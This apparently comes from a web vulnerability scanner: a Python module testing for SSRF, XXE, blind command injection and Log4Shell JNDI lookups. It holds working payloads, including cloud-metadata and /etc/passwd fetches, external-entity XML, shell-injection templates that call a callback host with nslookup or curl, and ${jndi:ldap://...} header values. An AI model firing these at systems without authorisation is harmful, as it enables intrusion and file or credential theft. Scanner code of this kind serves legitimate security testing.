"""Server-side request forgery, XML external entities, and blind injections
that only show through an out-of-band callback.

In-band (always on):
* SSRF  - URL-like parameters are pointed at a name that does not exist, at
          the cloud metadata service and at local files. Proof is a DNS error
          for our name, or the known content of such a file, in the answer
          (and not in the normal page).
* XXE   - XML bodies first get a harmless internal entity. Only when the
          answer shows that entities are expanded, external ones that read a
          local file follow. JSON / form bodies are also re-sent as XML
          (content-type switch).
Out-of-band (with --oast):
* SSRF / XXE / command injection / Log4Shell-style JNDI lookups / blind SSRF
  through headers: each probe carries a unique host, and a DNS or HTTP
  interaction from the target proves the server processed it.
"""

# These tests can involve a second system. External callbacks have separate privacy and
# authorization implications.
import json
import re
from typing import Any

from . import Check, register
from .compare import fill
from .injection import LFI_RE, runs_windows
from ..points import xml_escape, xml_text_nodes
from ..util import Prefiltered, rand_token

# -- which parameters hold an address -----------------------------------------------
URL_NAME = re.compile(
    r"(?i)(^|[_\-.])(url|uri|link|src|source|dest|destination|redirect|return|next|continue|"
    r"callback|webhook|hook|endpoint|feed|rss|host|domain|site|proxy|fetch|load|image|img|"
    r"avatar|icon|logo|document|doc|resource|target|forward|reference|ref|server|address|"
    r"preview|open|remote|api|location|path|file|page|import|download)($|[_\-.\d])")
URL_VALUE = re.compile(r"(?i)^(https?|ftp|file|gopher)://|^www\.|^[\w-]+(\.[\w-]+)+(/|$)")

# -- proof in the answer --------------------------------------------------------------
METADATA_RE = re.compile(r"(?m)^(ami-id|instance-id|local-ipv4|security-credentials|"
                         r"placement|hostname|iam)/?\s*$")
# "That host name does not exist", as the common HTTP clients put it.
DNS_ERROR_RE = Prefiltered(re.compile(
    r"getaddrinfo|ENOTFOUND|EAI_AGAIN|(?:could not|couldn't|cannot|can't|unable to|failed to) "
    r"(?:be )?(?:resolve|look ?up|find)|(?:name|host)\b.{0,40}not (?:be )?(?:known|resolved|found)|"
    r"no such host|UnknownHost|name resolution|nodename nor servname|gethostbyname|"
    r"no address associated|ERR_NAME_NOT_RESOLVED|NameResolutionError|does not resolve", re.I),
    ("getaddrinfo", "enotfound", "eai_again", "resol", "such host", "unknownhost", "look", "find",
     "found", "not known", "servname", "gethostbyname", "address associated"))


def _once(ctx, kind, req):
    """True the first time `kind` is run for this request template."""
    with ctx.kb_lock:
        done = ctx.kb.setdefault(f"once:{kind}", set())
        key = id(req)
        if key in done:
            return False
        done.add(key)
        return True


def url_like(pt):
    """Does the parameter take an address, judging by its name or its value?"""
    v = pt.orig if isinstance(pt.orig, str) else ""
    return bool(URL_NAME.search(pt.target or "") or URL_VALUE.search(v))


# -- SSRF -------------------------------------------------------------------------------
@register
class Ssrf(Check):
    name = "ssrf"
    kind = "point"
    order = 100
    description = "URL parameters fetched by the server (DNS error / metadata / file / callback)"

    def applies(self, ctx, pt):
        """Only parameters that take an address. A cookie rarely does."""
        return pt.where not in ("cookie",) and url_like(pt)

    def run(self, ctx, pt, st):
        v = pt.orig if isinstance(pt.orig, str) else ""
        full = not v or "://" in v or "/" in v          # a whole URL, or just a host name?
        if self._dns_error(ctx, pt, st, full) or self._content(ctx, pt, st):
            return
        if ctx.oast is not None:
            probe = ctx.oast.payload("ssrf", pt=pt, note=f"URL parameter {pt.target}",
                                     check=self.name)
            payload = probe.url if full else probe.address
            ctx.oast.set_payload(probe, payload)
            ctx.send(pt, payload)

    def _dns_error(self, ctx, pt, st, full):
        """Point the parameter at a name that cannot exist (.invalid is
        reserved for this). An answer that names a failed DNS lookup proves
        that the server itself tried to connect."""
        host = f"zq{rand_token(8)}.invalid"
        payload = f"http://{host}/" if full else host
        r = ctx.send(pt, payload)
        if r is None or not r.body:
            return False
        m = DNS_ERROR_RE.search(r.text)
        # the normal page must not talk about DNS errors by itself
        if not m or DNS_ERROR_RE.search(st["base"]["page"].text):
            return False
        # A page that repeats our address next to a general "not found" message
        # proves nothing: the same message for a harmless word means it is not DNS.
        other = ctx.send(pt, "zq" + rand_token(8))
        if other is not None:
            again = DNS_ERROR_RE.search(other.text)
            technical = re.search(r"(?i)getaddrinfo|ENOTFOUND|EAI_AGAIN|UnknownHost|resol|"
                                  r"servname|gethostbyname|such host", m.group())
            if again and not technical:
                return False
        st["hits"].add("ssrf")
        ctx.report("ssrf", "high", f"the server tried to look up {host}: {m.group()[:80]!r}",
                   pt=pt, payload=payload, resp=r, vector="AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N")
        return True

    def _content(self, ctx, pt, st):
        """Point it at addresses whose content is well known."""
        targets: list[tuple[str, Any, str]] = [
            ("http://169.254.169.254/latest/meta-data/", METADATA_RE,
             "AWS instance metadata listing")]
        if runs_windows(ctx):
            targets.append(("file:///c:/windows/win.ini", LFI_RE, "local file win.ini"))
        else:
            targets.append(("file:///etc/passwd", LFI_RE, "local file /etc/passwd"))
        normal = st["base"]["page"].text
        for payload, sig, what in targets:
            r = ctx.send(pt, payload)
            m = sig.search(r.text) if r is not None and r.body else None
            if not m or sig.search(normal):     # the page must not show it anyway
                continue
            st["hits"].add("ssrf")
            ctx.report("ssrf", "high", f"server fetched {payload} and returned {what} "
                       f"({m.group(0).strip()[:60]!r})", pt=pt, payload=payload, resp=r)
            return True
        return False


# -- blind injections, proven by a callback ------------------------------------------------
@register
class BlindCmdiOast(Check):
    """Commands that contact our host. Like the timing payloads, each one runs
    exactly once inside '...', "..." or no quotes (# starts a comment)."""
    name = "cmdi-oast"
    kind = "point"
    order = 45
    description = "Blind command injection proved by a DNS/HTTP callback (needs --oast)"
    TEMPLATES = ("{v};{c};# ';{c};# \";{c};# ",         # Unix
                 "{v}$({c})",                           # Unix, also when ; is filtered
                 "{v}&{c}&\"&{c}&\"")                   # Windows

    def applies(self, ctx, pt):
        """Without a callback server nobody would notice the command."""
        return ctx.oast is not None

    def run(self, ctx, pt, st):
        if "cmdi" in st["hits"]:
            return
        v = st["base"]["value"]
        for tmpl in self.TEMPLATES[2:] if runs_windows(ctx) else self.TEMPLATES:
            probe = ctx.oast.payload("cmdi", pt=pt, note="command output reached our host",
                                     check=self.name)
            # a name lookup is allowed nearly everywhere; without DNS use HTTP
            command = f"nslookup {probe.host}" if probe.dns else f"curl -s {probe.url}"
            payload = fill(tmpl.replace("{c}", command), v)
            ctx.oast.set_payload(probe, payload)
            ctx.send(pt, payload)


@register
class JndiOast(Check):
    name = "log4shell"
    kind = "point"
    order = 46
    description = "Log4Shell-style ${jndi:...} lookups (needs --oast)"

    def applies(self, ctx, pt):
        return ctx.oast is not None and ctx.oast.dns    # LDAP cannot reach an HTTP listener

    def run(self, ctx, pt, st):
        """One request; the proof is the callback that the logging library causes."""
        probe = ctx.oast.payload("rce", pt=pt, note="JNDI lookup (Log4Shell, CVE-2021-44228)",
                                 check=self.name, title="Log4Shell JNDI lookup (CVE-2021-44228)",
                                 cwe="CWE-917")
        payload = "${jndi:ldap://" + probe.host + "/a}"
        ctx.oast.set_payload(probe, payload)
        ctx.send(pt, payload)


@register
class OastHeaders(Check):
    """Some servers open the address in a Referer or log headers through a
    vulnerable Log4j. Both are invisible in the answer."""
    name = "oast-headers"
    kind = "site"
    order = 70
    description = "Blind SSRF / JNDI through Referer, X-Forwarded-* and similar headers"
    SSRF_HEADERS = ("Referer", "X-Forwarded-Host", "X-Forwarded-For", "X-Real-IP",
                    "True-Client-IP", "Contact", "From", "X-Wap-Profile", "Forwarded")
    JNDI_HEADERS = ("User-Agent", "X-Api-Version", "X-Forwarded-For", "Referer")

    def run(self, ctx, url):
        if ctx.oast is None:
            return
        headers = {}
        for h in self.SSRF_HEADERS:
            # Most of these carry only a host name, which needs DNS to be recognized.
            if not ctx.oast.dns and h not in ("Referer", "X-Wap-Profile"):
                continue
            p = ctx.oast.payload("ssrf", url=url, note=f"header {h}", check=self.name,
                                 detail=f"oast-header:{h}")
            val = {"Referer": p.url, "Contact": f"root@{p.host}", "From": f"root@{p.host}",
                   "X-Wap-Profile": p.url + "/wap.xml" if not p.url.endswith("/")
                   else p.url + "wap.xml",
                   "Forwarded": f"for={p.host};host={p.host}"}.get(h, p.host)
            ctx.oast.set_payload(p, f"{h}: {val}")
            headers[h] = val
        ctx.get(url, headers=headers)
        if not ctx.oast.dns:
            return
        headers = {}
        for h in self.JNDI_HEADERS:
            p = ctx.oast.payload("rce", url=url, note=f"JNDI lookup via header {h}",
                                 check=self.name, detail=f"jndi-header:{h}",
                                 title="Log4Shell JNDI lookup (CVE-2021-44228)", cwe="CWE-917")
            headers[h] = "${jndi:ldap://" + p.host + "/a}"
            ctx.oast.set_payload(p, f"{h}: {headers[h]}")
        ctx.get(url, headers=headers)


# -- XXE: building the documents ------------------------------------------------------------
_DECL = re.compile(r"^\s*<\?xml[^>]*\?>")
_DOCTYPE = re.compile(r"<!DOCTYPE[^>\[]*(\[[\s\S]*?\])?\s*>", re.I)
_ROOT = re.compile(r"<([A-Za-z_][\w:.-]*)")


def xxe_document(xml, idx, entity_decl, ref):
    """Insert a DOCTYPE carrying `entity_decl` and put `ref` (e.g. &bbx;) in
    text node `idx` (or inside the root element when there is no text)."""
    m = _DECL.match(xml)
    head = m.group(0) if m else '<?xml version="1.0" encoding="UTF-8"?>'
    rest = xml[m.end():] if m else xml
    rest = _DOCTYPE.sub("", rest, count=1)
    root = _ROOT.search(rest)
    if root is None:
        return None
    nodes = xml_text_nodes(rest)
    if nodes:
        s, e, _ = nodes[min(idx or 0, len(nodes) - 1)]
        rest = rest[:s] + ref + rest[e:]
    else:
        end = rest.find(">", root.end())
        if end == -1:
            return None
        if rest[end - 1] == "/":     # <root/>
            rest = rest[:end - 1] + ">" + ref + f"</{root.group(1)}>" + rest[end + 1:]
        else:
            rest = rest[:end + 1] + ref + rest[end + 1:]
    return f"{head}\n<!DOCTYPE {root.group(1)} [{entity_decl}]>\n{rest.lstrip()}"


def body_as_xml(req):
    """JSON / form body re-expressed as XML for the content-type switch test."""
    if req.body_type == "json":
        obj = req.body
    elif req.body_type == "form":
        obj = dict(req.body)
    else:
        return None

    def conv(o, tag):
        # an element name may only hold some characters and not start with a digit
        tag = re.sub(r"[^A-Za-z0-9_.-]", "_", str(tag)) or "item"
        if tag[0].isdigit() or tag[0] in ".-":
            tag = "n" + tag
        if isinstance(o, dict):
            return f"<{tag}>" + "".join(conv(v, k) for k, v in list(o.items())[:50]) + f"</{tag}>"
        if isinstance(o, list):
            return "".join(conv(v, tag) for v in o[:5]) or f"<{tag}/>"
        text = json.dumps(o) if isinstance(o, bool) or o is None else str(o)
        return f"<{tag}>{xml_escape(text)}</{tag}>"
    return '<?xml version="1.0" encoding="UTF-8"?>' + conv(obj, "root")


# -- XXE: the check ------------------------------------------------------------------------------
@register
class Xxe(Check):
    """Tests the XML parser of a request, so once per request is enough."""
    name = "xxe"
    kind = "point"
    order = 110
    description = "XML external entities (in-band file read, out-of-band, content-type switch)"

    def applies(self, ctx, pt):
        """XML bodies, and JSON or form bodies that may be accepted as XML, too."""
        req = pt.req
        if pt.where == "xml":
            return True
        return req.body_type in ("json", "form") and req.method in ("POST", "PUT", "PATCH")

    def _send(self, ctx, pt, doc, ctype="application/xml"):
        """The original request with `doc` as its body."""
        req = pt.req
        headers = {k: v for k, v in req.headers if k.lower() != "content-type"}
        headers["Content-Type"] = ctype
        return ctx.request(req.method, req.url, params=list(req.query) or None,
                           content=doc.encode("utf-8"), headers=headers,
                           form_submission=req.form)

    def _expands(self, ctx, pt, xml, idx, ctype):
        """Does the answer show the value of an entity we defined? The value
        is glued between two other words, so a page that merely repeats the
        document cannot look like an expanded entity."""
        a, b, c = (rand_token(6) for _ in range(3))
        doc = xxe_document(xml, idx, f'<!ENTITY bbx "{b}">', f"{a}&bbx;{c}")
        r = self._send(ctx, pt, doc, ctype) if doc else None
        return doc, r, r is not None and f"{a}{b}{c}" in r.text

    def run(self, ctx, pt, st):
        req = pt.req
        # -- the document to change: the request's own, or its JSON/form body as XML
        if pt.where == "xml":
            if not _once(ctx, "xxe", req):
                return
            xml, idx, switched = req.body, pt.idx or 0, False
            ctype = next((v for k, v in req.headers if k.lower() == "content-type"),
                         "application/xml")
        else:
            if not _once(ctx, "xxe-switch", req):
                return
            xml, idx, switched, ctype = body_as_xml(req), 0, True, "application/xml"
            if not xml:
                return
        how = " (JSON/form body re-sent as XML)" if switched else ""

        # -- harmless first: without expansion an external entity cannot show either
        doc, r, expands = self._expands(ctx, pt, xml, idx, ctype)
        if doc is None:
            return
        if expands:
            for path in ("file:///etc/passwd", "file:///c:/windows/win.ini"):
                doc2 = xxe_document(xml, idx, f'<!ENTITY bbx SYSTEM "{path}">', "&bbx;")
                r2 = self._send(ctx, pt, doc2, ctype) if doc2 else None
                if r2 is not None and LFI_RE.search(r2.text):
                    st["hits"].add("xxe")
                    ctx.report("xxe", "high", f"external entity read {path}{how}", pt=pt,
                               payload=doc2, resp=r2, detail="switch" if switched else None)
                    return

        # -- the parser may fetch an address without showing anything
        if ctx.oast is not None:
            probe = ctx.oast.payload("xxe", pt=pt, note="XML parser fetched an external DTD"
                                     + how, check=self.name,
                                     detail="oast-switch" if switched else "oast")
            dtd = probe.url.rstrip("/") + "/x.dtd"
            doc3 = xxe_document(xml, idx, f'<!ENTITY % bbx SYSTEM "{dtd}"> %bbx;', "")
            if doc3:
                ctx.oast.set_payload(probe, doc3)
                self._send(ctx, pt, doc3, ctype)

        if expands:
            ctx.report("xxe", "medium", "XML parser processes DTDs (an internal entity was "
                       "expanded); external entities may still be disabled - confirm with "
                       f"--oast{how}", pt=pt, payload=doc, resp=r, severity="low",
                       detail="dtd-enabled")
